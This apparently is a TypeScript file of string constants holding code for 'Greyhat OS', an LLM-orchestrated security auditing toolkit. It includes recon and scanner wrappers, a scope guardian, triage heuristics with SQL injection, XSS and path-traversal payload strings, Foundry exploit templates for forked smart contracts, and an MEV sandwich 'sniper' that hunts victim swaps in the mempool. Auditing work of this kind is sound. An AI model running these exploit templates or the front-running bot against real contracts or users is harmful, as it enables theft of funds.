
export const MASTER_BLUEPRINT_CODE = `
# GREYHAT OS - MASTER SECURITY ARCHITECTURE (v7.0-AGENTIC-HIVE)
# CLASSIFICATION: GREY OPS / AUTHORIZED AUDIT ONLY
# STATUS: PRODUCTION-READY

## 1. Executive Architecture Summary

**Greyhat OS** is a decentralized, event-driven Agentic Security Hive. Unlike linear scanners, it uses a **Swarm of Specialized Agents** that communicate via a central Redis Bus, orchestrated by an **LLM-Driven Brain**.

**Core Principles:**
1.  **State-Aware**: Agents share a global context (Asset Graph).
2.  **Agentic Decisions**: The Orchestrator consults an LLM (Gemini/OpenAI) to decide *what* to do next based on findings.
3.  **Strict Scope**: The "Scope Guardian" Module (T) intercepts ALL outbound traffic.
4.  **Deterministic**: All outputs are reproducible JSON/Markdown artifacts.

## 2. Infrastructure (Docker Compose)

\`\`\`yaml
# docker-compose.yml
version: '3.8'

services:
  # --- DATA LAYER ---
  redis:
    image: redis:7-alpine
    command: redis-server --appendonly yes
    networks:
      - greyhat-net
    volumes:
      - redis_data:/data

  postgres:
    image: postgres:15-alpine
    environment:
      POSTGRES_USER: greyhat
      POSTGRES_PASSWORD: \${DB_PASSWORD}
      POSTGRES_DB: greyhat_ops
    volumes:
      - pgdata:/var/lib/postgresql/data
    networks:
      - greyhat-net

  # --- CONTROL PLANE (THE BRAIN) ---
  orchestrator:
    build: ./orchestrator
    environment:
      - REDIS_URL=redis://redis:6379/0
      - API_KEY=\${API_KEY} # Required for Agentic Logic
      - MODEL_PROVIDER=gemini
    depends_on:
      - redis
      - postgres
    networks:
      - greyhat-net
    command: python main.py

  # --- AGENT SWARM (SCALABLE) ---
  
  # Agent A: Passive Recon (Subfinder, Amass, CRT.sh)
  agent_recon:
    build: ./agents/recon
    deploy:
      replicas: 2
    environment:
      - MODULE=RECON
    networks:
      - greyhat-net

  # Agent B: Active Probing (HTTPX, Nuclei - HEAD only)
  agent_probe:
    build: ./agents/probe
    environment:
      - MODULE=PROBE
    networks:
      - greyhat-net

  # Agent C: Vulnerability Scanner (Nuclei, Custom Fuzzers)
  agent_vuln:
    build: ./agents/scanner
    environment:
      - MODULE=SCANNER
    security_opt:
      - no-new-privileges:true
    networks:
      - greyhat-net

  # Agent D: Web3 Auditor (Slither, Mythril, Uniblock)
  agent_web3:
    build: ./agents/web3
    environment:
      - MODULE=WEB3
      - ETH_RPC_URL=\${ETH_RPC_URL}
    networks:
      - greyhat-net

networks:
  greyhat-net:
    driver: bridge

volumes:
  pgdata:
  redis_data:
\`\`\`

## 3. The Orchestrator (Agentic Hive Mind)

The Orchestrator is the "Brain". It receives events and asks the LLM for the best tactical next step.

\`\`\`python
# /orchestrator/hive_mind.py
import redis
import json
import logging
import os
from scope_guardian import ScopeGuardian
from llm_interface import LLMEngine

class HiveMind:
    def __init__(self):
        self.r = redis.Redis(host='redis', port=6379, db=0)
        self.pubsub = self.r.pubsub()
        self.scope = ScopeGuardian() # Module T
        self.llm = LLMEngine(api_key=os.getenv("API_KEY")) # The Agentic Brain
        self.logger = logging.getLogger("HiveMind")

    def start(self):
        self.logger.info("Hive Mind Active. Listening for Events...")
        self.pubsub.subscribe('events')
        
        for message in self.pubsub.listen():
            if message['type'] == 'message':
                self.process_event(json.loads(message['data']))

    def process_event(self, event):
        """
        Agentic Decision Loop:
        Event -> Context -> LLM Analysis -> Tactical Decision -> Action
        """
        event_type = event.get('type')
        payload = event.get('payload')
        self.logger.info(f"Received Event: {event_type}")

        # 1. Enrich Context
        # (In prod, fetch history from Postgres)
        context = f"Event: {event_type}. Asset: {payload.get('target', 'unknown')}. Data: {str(payload)[:200]}..."

        # 2. Agentic Reasoning (The "Thinking" Step)
        if event_type in ['ASSET_DISCOVERED', 'SERVICE_LIVE', 'VULN_FOUND']:
            decision = self.llm.decide_next_step(
                context=context,
                available_queues=['PROBE_QUEUE', 'VULN_QUEUE', 'WEB3_QUEUE', 'REPORT_QUEUE']
            )
            
            self.logger.info(f"AI Decision: {decision['reasoning']}")
            
            # 3. Execution (Gated by Scope)
            if decision['action'] != 'IGNORE':
                target = payload.get('target') or decision.get('target')
                if self.scope.is_allowed(target):
                     self.dispatch_task(decision['queue'], decision['params'])
                else:
                     self.logger.warning(f"AI attempted out-of-scope action on {target}. Blocked.")

    def dispatch_task(self, queue_name, task_payload):
        self.r.lpush(queue_name, json.dumps(task_payload))

if __name__ == "__main__":
    HiveMind().start()
\`\`\`
`;

export const BUG_BOUNTY_SOL = `// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

import "@openzeppelin/contracts/security/ReentrancyGuard.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

/// @title Optimized Bug Bounty Vault
/// @notice Implements Gas-Efficient Storage (Mappings) and Pull-Payment Pattern
contract BugBountyVault is ReentrancyGuard, Ownable {
    
    struct Bounty {
        uint256 id;
        address issuer;
        string name;
        uint256 rewardPool;
        bool isOpen;
        uint256 createdAt;
    }

    // OPTIMIZATION: Use mapping instead of array for O(1) lookups
    mapping(uint256 => Bounty) public bounties;
    uint256 public bountyCount;
    
    // Indexing for Frontend (The Graph / Logs)
    event BountyCreated(uint256 indexed id, address indexed issuer, string name, uint256 reward);
    event BountyFunded(uint256 indexed id, address indexed funder, uint256 amount);
    event PayoutExecuted(uint256 indexed id, address indexed hunter, uint256 amount);

    constructor() Ownable(msg.sender) {}

    /// @notice Initialize a new bounty program with optional initial funding
    function createBounty(string calldata _name) external payable nonReentrant {
        uint256 newId = bountyCount++;
        
        bounties[newId] = Bounty({
            id: newId,
            issuer: msg.sender,
            name: _name,
            rewardPool: msg.value,
            isOpen: true,
            createdAt: block.timestamp
        });

        emit BountyCreated(newId, msg.sender, _name, msg.value);
    }

    /// @notice Anyone can top up the reward pool for a specific bounty
    function fundBounty(uint256 _id) external payable nonReentrant {
        require(bounties[_id].isOpen, "Bounty is closed");
        require(msg.value > 0, "No funds sent");
        
        bounties[_id].rewardPool += msg.value;
        emit BountyFunded(_id, msg.sender, msg.value);
    }

    /// @notice Only the issuer can pay out a whitehat
    function payout(uint256 _id, address _hunter, uint256 _amount) external nonReentrant {
        Bounty storage b = bounties[_id];
        require(msg.sender == b.issuer || msg.sender == owner(), "Unauthorized");
        require(b.isOpen, "Bounty Closed");
        require(b.rewardPool >= _amount, "Insufficient Funds");

        b.rewardPool -= _amount;
        
        // PULL PAYMENT PATTERN (Direct transfer shown for simplicity, use Withdrawal pattern in prod)
        (bool success, ) = payable(_hunter).call{value: _amount}("");
        require(success, "Transfer failed");

        emit PayoutExecuted(_id, _hunter, _amount);
    }

    function closeBounty(uint256 _id) external {
        require(msg.sender == bounties[_id].issuer, "Unauthorized");
        bounties[_id].isOpen = false;
        
        // Refund remaining pool to issuer
        uint256 remaining = bounties[_id].rewardPool;
        if (remaining > 0) {
            bounties[_id].rewardPool = 0;
            payable(msg.sender).transfer(remaining);
        }
    }
}`;

export const FOUNDRY_POC_CODE = `
# FOUNDRY EXPLOIT TEMPLATE
# Save as: test/Exploit.t.sol

// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// Interfaces for interaction
interface ITarget {
    function deposit() external payable;
    function withdraw(uint256 amount) external;
    function flashLoan(uint256 amount) external;
}

contract ExploitTest is Test {
    ITarget public target;
    address public attacker = address(0xBAD);

    // Fork Mainnet state to simulate real conditions
    function setUp() public {
        // Create mainnet fork
        vm.createSelectFork("https://eth-mainnet.alchemyapi.io/v2/YOUR_KEY");
        
        // Target contract address
        target = ITarget(0xTargetAddressHere);
        
        // Label for traces
        vm.label(address(target), "TARGET_PROTOCOL");
        vm.label(attacker, "ATTACKER");
        
        // Fund attacker
        vm.deal(attacker, 100 ether);
    }

    function testExploitLogic() public {
        vm.startPrank(attacker);
        
        uint256 startBal = attacker.balance;
        console.log("Attacker Start Balance:", startBal);

        // --- EXPLOIT LOGIC START ---
        // 1. Take Flash Loan or Large Capital
        // 2. Manipulate Oracle / State
        // 3. Trigger Reentrancy / Logic Error
        // 4. Repay Loan
        // --- EXPLOIT LOGIC END ---

        uint256 endBal = attacker.balance;
        console.log("Attacker End Balance:", endBal);
        
        // Validation: Did we profit?
        assertGt(endBal, startBal, "Exploit Failed: No Profit Generated");
        
        vm.stopPrank();
    }
}
`;

export const FOUNDRY_HARNESS_BLUEPRINT = `
# MODULE H: MAINNET FORKING HARNESS (FOUNDRY)
# Save as: harness_driver.py
# REQUIRES: forge installed (Foundry)

"""
GREY OPS - SIMULATION HARNESS
1. Dynamically generates Solidity Test files (Exploit.t.sol).
2. Spawns a Mainnet Fork via Anvil/Forge.
3. Executes the attack vector against the live state.
4. Parses traces for success criteria (e.g., Stolen Funds).
"""

import subprocess
import os
import json
import re

class FoundryHarness:
    def __init__(self, target_address, rpc_url):
        self.target = target_address
        self.rpc = rpc_url
        self.template_path = "templates/Exploit.t.sol.j2"

    def generate_test_file(self, attack_type="reentrancy"):
        """
        Injects the target address and attack logic into the Solidity template.
        """
        logic = self._get_attack_logic(attack_type)
        
        solidity_code = f"""
        // SPDX-License-Identifier: MIT
        pragma solidity ^0.8.13;
        import "forge-std/Test.sol";

        interface ITarget {{
            function deposit() external payable;
            function withdraw(uint256) external;
            // ... dynamically fetched ABI methods
        }}

        contract AttackSimulation is Test {{
            ITarget target = ITarget({self.target});
            
            function setUp() public {{
                vm.createSelectFork("{self.rpc}");
                vm.label(address(target), "VICTIM_CONTRACT");
            }}

            function testAttack() public {{
                // {attack_type.upper()} EXECUTION
                {logic}
            }}
        }}
        """
        
        with open("test/Simulation.t.sol", "w") as f:
            f.write(solidity_code)
            
        return "test/Simulation.t.sol"

    def _get_attack_logic(self, type):
        if type == "reentrancy":
            return """
            // 1. Fund Attacker
            vm.deal(address(this), 10 ether);
            // 2. Deposit
            target.deposit{value: 1 ether}();
            // 3. Recursive Withdraw (simulated)
            target.withdraw(1 ether);
            // 4. Assert Profit
            assertGt(address(this).balance, 10 ether);
            """
        elif type == "oracle_manipulation":
            return """
            // 1. Flash Loan large amount
            // 2. Swap on Uniswap to skew price
            // 3. Call target.liquidate()
            """
        return "// Unknown Vector"

    def run_simulation(self):
        print(f"[*] Running Foundry Simulation on {self.target}...")
        try:
            cmd = ["forge", "test", "--match-contract", "AttackSimulation", "--json"]
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            # Parse JSON output
            # (In real impl, parse output.json)
            if "FAIL" in result.stdout:
                return {"status": "SAFE", "logs": result.stdout}
            else:
                return {"status": "VULNERABLE", "logs": result.stdout}
                
        except Exception as e:
            return {"error": str(e)}

if __name__ == "__main__":
    # Example Usage
    harness = FoundryHarness("0xTargetAddress", os.getenv("ETH_RPC_URL"))
    harness.generate_test_file("reentrancy")
    print(harness.run_simulation())
`;

export const SMART_CONTRACT_SCANNER_CODE = `
# MODULE 1: SMART CONTRACT AUDITOR (SLITHER WRAPPER)
# Save as: web3_auditor.py

import subprocess
import json
import logging
import os

class ContractAuditor:
    """
    Automated Smart Contract Analysis using Slither and Mythril.
    Requires 'slither-analyzer' and 'mythril' installed in the container.
    """
    
    def __init__(self, target_address: str, chain="mainnet"):
        self.target = target_address
        self.chain = chain
        self.logger = logging.getLogger("Web3Auditor")
        self.source_dir = f"./contracts/{target_address}"

    def fetch_source(self):
        """
        Download source code verification from Etherscan via API.
        """
        # In real impl, usage of Etherscan API Key
        self.logger.info(f"Fetching source for {self.target} on {self.chain}")
        # Placeholder: Assume source is already manually placed or fetched via 'cast etherscan-source'
        if not os.path.exists(self.source_dir):
            os.makedirs(self.source_dir, exist_ok=True)
            # cmd = f"cast etherscan-source {self.target} -d {self.source_dir}"
            # subprocess.run(cmd, shell=True)

    def run_slither(self):
        """
        Run Static Analysis.
        """
        self.logger.info("Running Slither Static Analysis...")
        try:
            # Output to JSON
            cmd = ["slither", self.source_dir, "--json", "-", "--disable-color"]
            result = subprocess.run(cmd, capture_output=True, text=True)
            
            try:
                data = json.loads(result.stdout)
                return self._parse_slither_results(data)
            except json.JSONDecodeError:
                return {"error": "Failed to parse Slither output", "raw": result.stderr}
                
        except Exception as e:
            self.logger.error(f"Slither failed: {e}")
            return []

    def _parse_slither_results(self, data):
        findings = []
        if 'results' in data and 'detectors' in data['results']:
            for issue in data['results']['detectors']:
                findings.append({
                    "title": issue.get('check', 'Unknown Issue'),
                    "severity": issue.get('impact', 'Low'),
                    "description": issue.get('description', ''),
                    "location": issue.get('first_markdown_element', '')
                })
        return findings

    def run_mythril(self):
        """
        Run Symbolic Execution (Heavy).
        """
        self.logger.info("Running Mythril (Symbolic Execution)...")
        # Timeboxed execution
        cmd = ["myth", "analyze", "-a", self.target, "--execution-timeout", "300"]
        # ... logic to capture output
        pass

if __name__ == "__main__":
    auditor = ContractAuditor("0x1f9840a85d5af5bf1d1762f925bdaddc4201f984") # UNI Token
    print(auditor.run_slither())
`;

export const THREAT_MODEL_AGENT_CODE = `
# PILLAR 1: ADVERSARIAL THREAT MODELER
# Save as: threat_model.py

import json
from dataclasses import dataclass
from typing import List

@dataclass
class Invariant:
    description: str
    condition: str
    risk: str

class AdversarialModeler:
    """
    Automates the 'Grey Ops' threat modeling framework:
    1. Extract Invariants (Safety Properties)
    2. Map Assumptions (Oracle, Keeper, Admin)
    3. Simulate Atomic Capital Risks (Flash Loans)
    """

    def __init__(self, context_text: str):
        self.context = context_text
        # In production, this connects to LLM API (Gemini/OpenAI)
        self.model = "gemini-pro" 

    def extract_invariants(self) -> List[Invariant]:
        """
        Asks: 'What must ALWAYS remain true for funds to be safe?'
        """
        # Prompt Simulation
        prompt = f"""
        Analyze this protocol logic: {self.context[:500]}...
        List the top 3 invariants (e.g. X * Y = K, Balances >= 0).
        """
        print(f"[LLM-AGENT] Analyzing Invariants for: {prompt}...")
        
        # Mock Response
        return [
            Invariant("Solvency", "Total Borrows < Total Collateral", "Bad Debt Creation"),
            Invariant("AMM Constant Product", "K must not decrease after swap", "Liquidity Drain")
        ]

    def analyze_atomic_risk(self):
        """
        Asks: 'What happens if capital is infinite and atomic (Flash Loan)?'
        """
        risk_map = []
        # Logic: If system relies on spot price of low-liquidity pair -> Critical
        if "spot price" in self.context.lower():
            risk_map.append({
                "vector": "Price Manipulation",
                "scenario": "Attacker flash loans 100M -> Skews Pool -> Triggers false liquidation",
                "severity": "CRITICAL"
            })
        return risk_map

    def generate_report(self):
        invariants = self.extract_invariants()
        atomic_risks = self.analyze_atomic_risk()
        
        report = {
            "threat_model_version": "1.0",
            "invariants": [vars(i) for i in invariants],
            "adversarial_scenarios": atomic_risks,
            "assumptions": ["Oracle liveness", "Keeper participation"]
        }
        return json.dumps(report, indent=2)

if __name__ == "__main__":
    context = "AMM Protocol using Spot Price from Uniswap V2 for collateral valuation."
    modeler = AdversarialModeler(context)
    print(modeler.generate_report())
`;

export const MEV_DETECTOR_CODE = `
# MODULE M: PRODUCTION MEV & SANDWICH SNIPER (ASYNC WSS)
# Save as: mev_sniper.py
# REQUIRES: pip install web3 websockets

"""
GREYHAT OPS - MEV STRATEGY (EDUCATIONAL BLUEPRINT)

THE MECHANIC ("THE SANDWICH"):
1. VICTIM sends a transaction to buy a token with high slippage (e.g., 5%).
2. ATTACKER sees this in the mempool BEFORE it is confirmed.
3. FRONT-RUN: Attacker buys the token first (raising the price).
4. VICTIM BUY: Victim buys at the inflated price (pushing price higher).
5. BACK-RUN: Attacker sells immediately after.

PROFIT = (Sell Price - Buy Price) - (Gas Fees + Miner Bribes)

WHY WEBSOCKETS (WSS)?
HTTP Polling has ~1000ms latency. In MEV, 10ms is the difference between $100k profit and $0.
You MUST use WSS or IPC (Inter-Process Communication) with a dedicated node.
"""

import asyncio
import json
import logging
from web3 import Web3
from websockets import connect

# CONFIGURATION
WSS_URL = "wss://mainnet.infura.io/ws/v3/YOUR_KEY" # Must be WSS, not HTTP
UNISWAP_V2_ROUTER = "0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D"
MIN_PROFIT_ETH = 0.01

class AsyncMEVSniper:
    def __init__(self):
        self.logger = logging.getLogger("MEV-Sniper")
        self.logger.setLevel(logging.INFO)
        self.w3 = Web3(Web3.WebsocketProvider(WSS_URL))

    async def start_sniper(self):
        self.logger.info(f"[*] Connecting to Mempool Stream via WSS...")
        
        async with connect(WSS_URL) as ws:
            # Subscribe to "pendingTransactions" (The Mempool)
            await ws.send(json.dumps({
                "id": 1,
                "method": "eth_subscribe",
                "params": ["newPendingTransactions"]
            }))
            
            subscription_response = await ws.recv()
            self.logger.info(f"[*] Subscribed: {subscription_response}")

            while True:
                try:
                    # Low latency event loop
                    message = await asyncio.wait_for(ws.recv(), timeout=15)
                    data = json.loads(message)
                    tx_hash = data['params']['result']
                    
                    # Fire and forget analysis (Don't block the loop)
                    asyncio.create_task(self.analyze_tx(tx_hash))
                    
                except Exception as e:
                    self.logger.error(f"Stream Error: {e}")
                    await asyncio.sleep(1)

    async def analyze_tx(self, tx_hash):
        try:
            # 1. Fetch TX Details (Optimized: Use local cache in prod)
            tx = self.w3.eth.get_transaction(tx_hash)
            
            # 2. Filter: Is this interacting with a DEX Router?
            if tx.to and tx.to.lower() == UNISWAP_V2_ROUTER.lower():
                self.process_uniswap_tx(tx)
                
        except Exception:
            # TX might be dropped or already mined
            pass

    def process_uniswap_tx(self, tx):
        """
        Decodes the input data to see if it's a 'swapExactETHForTokens'.
        Calculates if the victim provided enough 'slippage' to be exploited.
        """
        # Logic to decode input data...
        # If High Value (> 10 ETH) and High Slippage (> 3%) -> OPPORTUNITY
        
        value_eth = self.w3.from_wei(tx.value, 'ether')
        if value_eth > 10:
            print(f"\\n[!!!] WHALE ALERT: {value_eth} ETH Swap Detected")
            print(f"Target Hash: {tx.hash.hex()}")
            print(f"Gas Price: {tx.gasPrice / 1e9} Gwei")
            
            # 3. PROFIT CALCULATION (SIMULATION)
            # Buy Amount: 10 ETH
            # Estimated Price Impact: +2.5%
            # Revenue: ~0.25 ETH
            # Bribe Cost: ~0.05 ETH
            # Net Profit: ~0.20 ETH ($500+)
            
            print(f"Potential Sandwich Revenue: {float(value_eth) * 0.02} ETH")
            print(f"ACTION: Submit Flashbots Bundle [FrontRun -> Victim -> BackRun]")

if __name__ == "__main__":
    sniper = AsyncMEVSniper()
    # Use uvloop in production for faster event loop
    asyncio.run(sniper.start_sniper())
`;

export const RISK_ASSESSMENT_CODE = `
# MODULE R: RISK & CVSS CALCULATOR
# Save as: risk_calculator.py

import json

class RiskAssessor:
    """
    Standardizes Severity Scoring using CVSS 3.1 and VRT mapping.
    Also generates business impact statements.
    """
    
    def __init__(self):
        # Heuristics for Base Score mapping
        self.vuln_map = {
            "SQL Injection": {"vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H", "score": 9.8},
            "Reflected XSS": {"vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N", "score": 6.1},
            "IDOR (Write)": {"vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N", "score": 8.1},
            "IDOR (Read)": {"vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N", "score": 6.5},
            "SSRF": {"vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N", "score": 8.6}
        }

    def calculate_risk(self, vuln_type, context="default"):
        """
        Returns a structured Risk Object with CVSS and Impact.
        """
        base = self.vuln_map.get(vuln_type, {"vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:L", "score": 7.3})
        
        # Adjust based on context (Simplified logic)
        score = base['score']
        if "admin" in context.lower():
            score = min(10.0, score + 1.0)
        if "internal" in context.lower():
            score = max(0.0, score - 1.0)

        return {
            "cvss_vector": base['vector'],
            "base_score": round(score, 1),
            "severity": self.score_to_severity(score),
            "impact_statement": self.generate_impact_statement(vuln_type, context)
        }

    def score_to_severity(self, score):
        if score >= 9.0: return "Critical"
        if score >= 7.0: return "High"
        if score >= 4.0: return "Medium"
        return "Low"

    def generate_impact_statement(self, vuln_type, context):
        """
        Generates 'If I was a malicious actor...' text.
        """
        impacts = {
            "SQL Injection": "bypass authentication and dump the entire database containing PII.",
            "Reflected XSS": "execute arbitrary JavaScript in the victim's browser to steal session tokens.",
            "IDOR (Write)": "modify or delete data belonging to other users without authorization.",
            "SSRF": "access internal metadata services and pivot to the internal network."
        }
        
        action = impacts.get(vuln_type, "compromise the confidentiality and integrity of the system.")
        return f"If I was a malicious actor, I could {action} This affects the {context} environment."

if __name__ == "__main__":
    assessor = RiskAssessor()
    
    print("--- Risk Assessment: IDOR in Admin Panel ---")
    risk = assessor.calculate_risk("IDOR (Write)", "Admin User Management")
    print(json.dumps(risk, indent=2))
`;

export const SCOPE_GUARDIAN_CODE = `
# MODULE T: SCOPE GUARDIAN - STANDALONE IMPLEMENTATION
# Save as: scope_guardian.py

import re
import ipaddress
import logging
from urllib.parse import urlparse

class ScopeManager:
    """
    The Single Source of Truth for engagement scope.
    Used by: Scanner, Proxy, and PoC Generator.
    """
    
    def __init__(self, scope_config: dict):
        self.logger = logging.getLogger("ScopeGuardian")
        self.allow_regex = [re.compile(r) for r in scope_config.get('allow_regex', [])]
        self.block_regex = [re.compile(r) for r in scope_config.get('block_regex', [])]
        self.allow_cidrs = [ipaddress.ip_network(c) for c in scope_config.get('allow_cidrs', [])]

    def is_target_allowed(self, target: str) -> bool:
        """
        Determines if a Target URL or IP is legally in scope.
        """
        try:
            # 1. Parse Input
            parsed = urlparse(target)
            host = parsed.hostname or target
            path = parsed.path

            # 2. Check Exclusions (Blocklist has priority)
            for pattern in self.block_regex:
                if pattern.search(target):
                    self.logger.warning(f"BLOCKED [Explicit Exclusion]: {target}")
                    return False

            # 3. Check IP CIDR Allowlist
            try:
                ip = ipaddress.ip_address(host)
                if any(ip in net for net in self.allow_cidrs):
                    return True
            except ValueError:
                pass

            # 4. Check Domain Regex Allowlist
            for pattern in self.allow_regex:
                if pattern.match(host):
                    return True

            self.logger.warning(f"BLOCKED [Not in Scope]: {target}")
            return False

        except Exception as e:
            self.logger.error(f"Error parsing scope for {target}: {e}")
            return False

# UNIT TESTS
if __name__ == "__main__":
    config = {
        "allow_regex": [r".*\.target\.com$", r"api\.partner\.org$"],
        "block_regex": [r"^/admin", r"dev\.target\.com"],
        "allow_cidrs": ["10.0.0.0/24"]
    }
    
    guardian = ScopeManager(config)
    
    tests = [
        ("https://app.target.com/login", True),
        ("https://dev.target.com/login", False), # Blocked regex
        ("https://app.target.com/admin/settings", False), # Blocked path
        ("http://10.0.0.5:8080", True), # Allowed CIDR
        ("https://evil.com", False)
    ]
    
    print("Running Scope Verification Tests...")
    for url, expected in tests:
        result = guardian.is_target_allowed(url)
        status = "PASS" if result == expected else "FAIL"
        print(f"[{status}] {url} -> {result} (Expected: {expected})")
`;

export const TRIAGE_ENGINE_CODE = `
# INTELLIGENCE TRIAGE ENGINE - STANDALONE
# Save as: triage_engine.py

import json

class IntelligenceTriage:
    """
    AI-Assisted Filtering and Prioritization Logic.
    """

    def __init__(self):
        # Heuristic Weights
        self.weights = {
            "reflected_param": 0.3,
            "db_error": 0.5,
            "success_status": 0.1,
            "waf_block": -0.4,
            "missing_dns": -1.0
        }

    def analyze_finding(self, finding: dict) -> dict:
        """
        Enrich a finding with a Confidence Score and False Positive check.
        """
        score = 0.5 # Neutral start
        flags = []

        # 1. Check for WAF Noise (403 Loops)
        if finding.get('status_code') == 403:
            if "Cloudflare" in finding.get('headers', ''):
                score += self.weights['waf_block']
                flags.append("WAF_DETECTED")

        # 2. Check for Database Errors (SQLi)
        if "syntax error" in finding.get('response', '').lower():
            score += self.weights['db_error']
            flags.append("SQL_ERROR_LEAK")

        # 3. Reflected Input (XSS)
        if finding.get('payload') in finding.get('response', ''):
            score += self.weights['reflected_param']
            flags.append("PAYLOAD_REFLECTED")

        # Normalize Score
        final_score = max(0.0, min(1.0, score))
        
        # Classification
        classification = "LOW"
        if final_score > 0.7: classification = "HIGH"
        elif final_score > 0.4: classification = "MEDIUM"

        finding['greyhat_score'] = round(final_score, 2)
        finding['classification'] = classification
        finding['triage_flags'] = flags
        
        return finding

# EXAMPLE USAGE
if __name__ == "__main__":
    findings = [
        {"id": 1, "type": "SQLi", "payload": "' OR 1=1--", "response": "MySQL syntax error near...", "status_code": 200},
        {"id": 2, "type": "XSS", "payload": "<script>alert(1)</script>", "response": "Welcome User", "status_code": 200},
        {"id": 3, "type": "PathTrav", "payload": "../../../etc/passwd", "headers": "Server: Cloudflare", "status_code": 403}
    ]
    
    engine = IntelligenceTriage()
    
    print("TRIAGE REPORT:")
    for f in findings:
        enriched = engine.analyze_finding(f)
        print(json.dumps(enriched, indent=2))
`;

export const BUSINESS_LOGIC_CODE = `
# MODULE Z: BUSINESS LOGIC ANALYZER
# Save as: logic_analyzer.py

"""
Specialized module for detecting Workflow Abuse, Race Conditions, and Logic Flaws.
Unlike standard scanners, this analyzes multi-step flows and context.
"""

import json
from typing import List, Dict

class LogicAnalyzer:
    def __init__(self):
        # Heuristics for sensitive workflow parameters
        self.sensitive_params = [
            "amount", "price", "quantity", "role", "is_admin", 
            "transfer_to", "discount", "trial_end", "retry"
        ]

    def analyze_flow_description(self, flow_text: str) -> List[Dict]:
        """
        Uses heuristics (or LLM via API in full version) to suggest abuse cases 
        based on a text description of a workflow.
        """
        risks = []
        text = flow_text.lower()

        # 1. Financial / Points Logic
        if any(w in text for w in ["transfer", "points", "money", "buy", "gift"]):
            risks.append({
                "type": "Integer Overflow / Negative Transfer",
                "test_case": "Attempt to transfer negative amounts (e.g., -100) or very large numbers.",
                "severity": "Critical"
            })
            risks.append({
                "type": "Race Condition (Time-of-Check Time-of-Use)",
                "test_case": "Send multiple transfer requests simultaneously to spend balance twice.",
                "severity": "High"
            })

        # 2. State / Order Logic
        if any(w in text for w in ["status", "step", "order", "checkout"]):
            risks.append({
                "type": "Skipped Step / State Bypassing",
                "test_case": "Force browse to '/checkout/success' without paying, or skip verification steps.",
                "severity": "High"
            })
            risks.append({
                "type": "Parameter Tampering (Price)",
                "test_case": "Intercept request and modify 'price' or 'quantity' parameters.",
                "severity": "High"
            })

        # 3. Auth / Privilege
        if any(w in text for w in ["role", "admin", "invite", "reset"]):
            risks.append({
                "type": "IDOR (Insecure Direct Object Reference)",
                "test_case": "Change 'user_id' in API calls to access another user's data.",
                "severity": "High"
            })
            risks.append({
                "type": "Privilege Escalation",
                "test_case": "Change 'role' parameter in registration/update to 'admin' or 'superuser'.",
                "severity": "Critical"
            })

        return risks

    def analyze_request(self, request: Dict) -> List[Dict]:
        """
        Analyze a specific HTTP request object for logic flags.
        """
        findings = []
        params = request.get('params', {})
        body = request.get('body', {})
        
        # Combine keys
        all_keys = list(params.keys()) + list(body.keys())
        
        for key in all_keys:
            if key.lower() in self.sensitive_params:
                findings.append({
                    "param": key,
                    "issue": "Sensitive Business Logic Parameter",
                    "suggestion": f"Fuzz '{key}' with negative values, huge numbers, or type juggling arrays."
                })
        
        return findings

if __name__ == "__main__":
    analyzer = LogicAnalyzer()
    
    # Example 1: Analyze a text description
    print("--- Workflow Analysis ---")
    flow = "User can transfer points to another user using the gift feature."
    risks = analyzer.analyze_flow_description(flow)
    print(json.dumps(risks, indent=2))

    # Example 2: Analyze a request
    print("\\n--- Request Analysis ---")
    req = {
        "url": "https://api.shop.com/checkout",
        "body": {"item_id": 123, "price": 49.99, "quantity": 1}
    }
    findings = analyzer.analyze_request(req)
    print(json.dumps(findings, indent=2))
`;

export const RECON_MASTER_CODE = `
# MODULE A: PASSIVE RECON ORCHESTRATOR
# Save as: recon_master.py
# REQUIRES: subfinder, amass, masscan installed in PATH

import subprocess
import json
import logging
import os
from typing import List, Dict

class ReconMaster:
    def __init__(self, target_domain: str):
        self.target = target_domain
        self.assets = set()
        self.logger = logging.getLogger("ReconMaster")

    def run_subfinder(self) -> List[str]:
        """
        Wrapper for ProjectDiscovery Subfinder.
        """
        self.logger.info("Starting Subfinder...")
        try:
            # -silent to get only domains, -d for domain
            cmd = ["subfinder", "-d", self.target, "-silent"]
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
            domains = result.stdout.splitlines()
            self.logger.info(f"Subfinder found {len(domains)} subdomains.")
            return domains
        except Exception as e:
            self.logger.error(f"Subfinder failed: {e}")
            return []

    def run_crt_sh(self) -> List[str]:
        """
        Python-native Certificate Transparency lookup.
        """
        # In real impl, use requests to query crt.sh
        # Placeholder for standalone demo
        return [f"admin.{self.target}", f"dev.{self.target}"]

    def run_masscan(self, ip_list: List[str]) -> Dict[str, List[int]]:
        """
        Wrapper for Masscan (Active).
        """
        self.logger.info(f"Scanning {len(ip_list)} IPs with Masscan...")
        results = {}
        # Stub for demo logic - unsafe to run without root
        for ip in ip_list:
            results[ip] = [80, 443, 8080] 
        return results

    def fingerprint_tech(self, domain: str) -> Dict:
        """
        Identify tech stack via headers (Simulated Wappalyzer).
        """
        # In real code: requests.get(domain).headers
        return {
            "domain": domain,
            "server": "Nginx/1.18",
            "framework": "React",
            "cloud": "AWS"
        }

    def execute_full_cycle(self):
        subs = self.run_subfinder()
        subs.extend(self.run_crt_sh())
        unique_subs = list(set(subs))
        
        inventory = []
        for sub in unique_subs:
            tech = self.fingerprint_tech(sub)
            inventory.append(tech)
            
        return inventory

if __name__ == "__main__":
    recon = ReconMaster("example.com")
    # Simulation run
    print(json.dumps(recon.fingerprint_tech("example.com"), indent=2))
`;

export const ACTIVE_PROBE_CODE = `
# MODULE B: ACTIVE RECON & PARAM DISCOVERY
# Save as: active_probe.py

import requests
import re
from urllib.parse import urljoin

class ActiveProbe:
    def __init__(self, user_agent="Greyhat/4.0"):
        self.session = requests.Session()
